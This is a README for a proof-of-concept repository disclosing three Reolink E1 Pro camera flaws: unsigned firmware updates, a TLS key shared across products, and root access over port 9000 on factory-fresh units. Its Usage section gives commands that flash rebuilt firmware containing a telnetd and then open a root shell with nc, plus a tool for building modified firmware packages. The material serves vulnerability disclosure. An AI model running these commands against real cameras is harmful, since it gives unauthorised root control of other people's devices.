# re0link

Reolink E1 Pro bugs, reported to Reolink in December 2026. All reproduce from
public firmware.

1. **Unsigned firmware update (CWE-347).** The updater checks only the pak
   magic, board ID, and CRC-32 — no signature, no secure boot, and "version
   differs" allows downgrades.
2. **Shared TLS key (CWE-321).** Every image ships the same HTTPS key/cert
   (`self.key` md5 `0206283fd94ad3e524faa22252522433`), shared across 67
   products.
3. **Out-of-the-box root over port 9000 (Baichuan).** A fresh camera has a
   blank admin password and only TCP 9000 open, and the unsigned pak upload is
   reachable over Baichuan cmd 67.

## Usage

Root a factory-fresh E1 Pro (downloads the matching firmware, rebuilds it with
a 1 KB static telnetd, flashes it):

```bash
uv run poc/3-baichuan-chain/root9000.py root <camera-ip>
sleep 60
nc <camera-ip> 23   # uid=0(root)
```

Other entry points:

```bash
uv run poc/3-baichuan-chain/root9000.py probe <camera-ip>          # read-only VersionInfo
uv run poc/3-baichuan-chain/build_pwn_pak.py <stock.pak> out.pak   # build pak only
uv run poc/2-hardcoded-tls-key/keycheck.py <image>                 # TLS key md5
uv run poc/1-unsigned-firmware/pak.py list|extract|build <pak> ... # pak tool
```

Building needs `mksquashfs`, `unsquashfs`, and `ubinize` (mtd-utils);
`root9000.py` declares `pycryptodome`. Baichuan framing/crypto ported from
[reolink_aio](https://github.com/starkillerOG/reolink_aio) (MIT).
